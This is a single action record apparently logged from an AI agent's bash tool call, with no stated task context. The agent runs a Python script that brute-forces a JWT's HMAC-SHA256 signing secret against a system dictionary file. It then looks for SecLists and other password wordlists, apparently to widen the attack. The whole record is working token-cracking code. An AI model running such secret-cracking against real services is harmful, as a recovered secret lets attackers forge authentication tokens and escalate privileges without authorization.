# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\n# /usr/share/dict/words + other system lists\nimport os\ncands = ['/usr/share/dict/words']\nfound=None\nfor f in cands:\n    if not os.path.exists(f): continue\n    n=0\n    for line in open(f,'rb'):\n        w=line.rstrip()\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(w,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=w; break\n    print(f, 'attempts', n, 'found', found)\n    if found: break\nEOF\nls /usr/share/seclists 2\u003e/dev/null | head; find /usr/share -maxdepth 2 -name '*password*' 2\u003e/dev/null | head","timeout":120},"identifier":"jwt_other_wordlists"}
```

